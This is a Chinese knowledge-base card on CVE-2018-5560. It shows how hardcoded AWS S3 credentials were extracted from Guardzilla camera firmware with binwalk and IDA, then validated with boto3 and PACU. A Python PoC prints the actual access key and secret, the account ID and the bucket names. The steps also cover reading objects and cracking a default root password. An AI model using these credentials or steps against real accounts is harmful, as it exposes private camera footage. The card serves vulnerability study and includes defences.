---
id: code-analysis-reverse-firmware-hardcoded-aws-s3-credentials-boto3
title: Guardzilla 摄像机固件硬编码 AWS S3 凭证（CVE-2018-5560）：binwalk 解包 + IDA 定位 accessKeyId/secretAccessKey，boto3 列桶与 PACU 验证后接管账号 S3
type: scenario
domain: code-analysis
path: code-analysis/reverse/firmware
technique: firmware-hardcoded-aws-s3-credential-boto3-enum
tags:
- firmware
- iot
- aws
- s3
- hardcoded-credential
- ida
- binwalk
- boto3
- pacu
- cloud
cve:
- CVE-2018-5560
severity: high
confidence: medium
affected_versions: Guardzilla GZ501W（受影响产品节确认；概述称 GZ521WB，截图表格写 GZ521W；其他型号未测试）
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1379
  verified_at: '2026-12-18T20:46:04+08:00'
  notes: 已对照原文全文与 7 张截图核对：img01 设备表写 GZ521W、img02 显示 main.exe/daemon.exe 为 ELF32 ARM、解释器 /lib/ld-uClibc.so.0（main stripped）、img03-05 的 accessKeyIdG/secretAccessKeyG/hostName/bucket 常量与 AK/SK、s3.amazonaws.com、motion-detection 一致、img06-07 外联 IP/域名；boto3 list_buckets 的 12 个桶与 PACU whoami JSON 与原文一致。原文未展示下载桶内对象，卡内已标注边界；PoC 未复跑。affected_versions 按原文：受影响产品节 GZ501W，概述 GZ521WB，截图 GZ521W。
url: /docs/code-analysis/reverse/firmware/code-analysis-reverse-firmware-hardcoded-aws-s3-credentials-boto3/
draft: false
kb_aliases:
- Guardzilla 硬编码 AWS 凭证
- 固件硬编码 S3 accessKey
- 固件云凭证提取
- main.exe accessKeyId
- boto3 list_buckets 验证硬编码凭证
- CVE-2018-5560
---

## 一句话结论

Guardzilla 摄像机固件的 `main.exe` 里硬编码了 AWS IAM 用户 motion-detection 的 accessKeyId/secretAccessKey（与 `s3.amazonaws.com`、bucket 名成组出现）；把固件解包后用 IDA/strings 读出这对凭证，交给 boto3 或 PACU 即可验证凭证有效并列出该账号下 12 个 S3 bucket（含 free-video-storage、premium-video-storage 等视频存储桶），原文称该凭证对账号所有 S3 bucket 有访问权限。

## 原理

- **固件即凭证**：设备端程序要免登录把监控视频/图片上传到自家 S3，厂商把长期 AK/SK 直接编译进固件二进制。固件可从芯片提取，用 binwalk 解出 SquashFS/JFFS2 文件系统后对 ELF 程序静态分析即拿到明文凭证。
- **字符串成组出现**：`main.exe`（ELF 32-bit ARM，动态链接 `/lib/ld-uClibc.so.0`，stripped）的 `.data` 中有成组常量 `accessKeyId` / `secretAccessKey` / `hostName` / `bucket`（IDA 中导出名为 accessKeyIdG / secretAccessKeyG / hostName / bucket），值形如 `AKIA...`（20 位 AK）、40 位 SK、`s3.amazonaws.com`、`motion-detection`——字段命名与 AWS SDK 的凭证配置一致，看到即可判定为 AWS 长期凭证。
- **为什么可用**：这是长期（非 STS 临时）IAM 用户凭证；原文用 boto3 `list_buckets()` 验证成功，返回 12 个桶和 Owner；PACU `whoami` 显示身份为 `arn:aws:iam::036770821135:user/motion-detection`（KeyAlias Guardzilla），Groups/Policies 为空（枚举不到更多策略）。
- **权限判断**：`get_bucket_policy(Bucket='motion-detection')` 返回 `NoSuchBucketPolicy`（桶无显式策略，靠账号内 IAM 授权）；原文称该凭证对账号全部 S3 bucket 有无限访问权限，测试中未访问用户数据但可查看/下载桶内文件与视频。

## 触发条件

- 能拿到设备固件（芯片读取、升级包、OTA 包等任意途径）。
- 固件未加密/未混淆或可解包；设备端程序里确实嵌入了云凭证。
- 凭证未吊销，且攻击者能访问 S3 端点（需能运行 boto3/awscli/PACU 等 AWS API 工具）。

## 利用步骤

1. 从芯片提取固件并用 binwalk 解出 SquashFS/JFFS2 文件系统，沿启动链 `boot.sh` → startapp → `main.exe` / `daemon.exe` 定位核心程序，确认 `main.exe` 为 ELF 32-bit ARM 动态链接、stripped。
2. `strings` 搜 `AKIA`、`s3.amazonaws.com`、`secret` 等关键字；IDA 打开 `main.exe`，在 `.data` 中看成组的 accessKeyId / secretAccessKey / hostName / bucket 常量（交叉引用确认被视频上传线程使用）。
3. 用 boto3 建 S3 client（原文脚本 region 用 `us-west-1`），`list_buckets()` 验证凭证有效并枚举桶；`get_bucket_policy` 看桶策略。
4. 用 PACU 导入凭证跑 `whoami` 看身份与授权；随后用 `list_objects_v2` / `get_object` 按桶读取对象。
5. 若凭证已失效，退回阅读 main.exe 上传逻辑找其他鉴权方式。

## PoC

```python
import boto3
s3 = boto3.client('s3', aws_access_key_id='AKIAJQDP34RKL7GGV7OQ',
                  aws_secret_access_key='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',
                  region_name='us-west-1')
print(s3.list_buckets())
# 原文返回 12 个 bucket：facial-detection / free-video-storage /
# free-video-storage-persist / premium-video-storage / premium-video-storage-persist /
# motion-detection / setup-videos / gz-rds-backups / gz-test-bucket /
# elasticbeanstalk-us-west-2-036770821135 / rekognition-video-console-demo-... / wowza-test-bucket
print(s3.get_bucket_policy(Bucket='motion-detection'))
# -> An error occurred (NoSuchBucketPolicy) ... The bucket policy does not exist
```

```text
# PACU
import_keys <AK> <SK>
whoami
# UserName/arn: aws::iam::036770821135:user/motion-detection, KeyAlias Guardzilla,
# Groups [], Policies []
```

## 变体与关联

- 同类：任何固件/移动端二进制硬编码云凭证（AWS `AKIA`、阿里云 OSS AK/SK `LTAI`、腾讯云 SecretId 等）套路一致：解包 → strings/IDA 找前缀或 `accessKey`/`secretKey` 字段名 → SDK 验证 → 列桶/接管。
- 同设备其他线索：固件 `/etc/shadow` 的 root DES 哈希可爆破出默认口令（原文得到 GMANCIPC，与固件 shadow 爆破卡同类）；23 端口默认开 `ipc login` 提示符。
- 原文另列 OpenSSL 1.0.1g 的多条已知 DoS/内存破坏 CVE，属拒绝服务类，不在本卡范围。
- 边界：凭证被吊销/轮换、固件加密、凭证仅限单桶或最小权限、桶策略限制来源时，收益收紧；原文未展示直接下载桶内对象，仅证明 list_buckets 成功与权限声明。

## 检测与防御

- 检测：固件/客户端二进制中出现 `AKIA`/`ASIA` 前缀或 secretAccessKey 字面量；CloudTrail 中出现该 IAM 用户来自非设备网段的 list_buckets/GetObject 调用；S3 访问日志异常。
- 修复：不要把长期 AK/SK 编译进固件，改用设备证书或 STS/Cognito 等临时凭证；必须使用时按设备限权并支持轮换吊销。
- 加固：IAM 最小权限（单桶/单前缀）、开启 CloudTrail 与 S3 访问日志告警，泄露 AK 及时禁用。
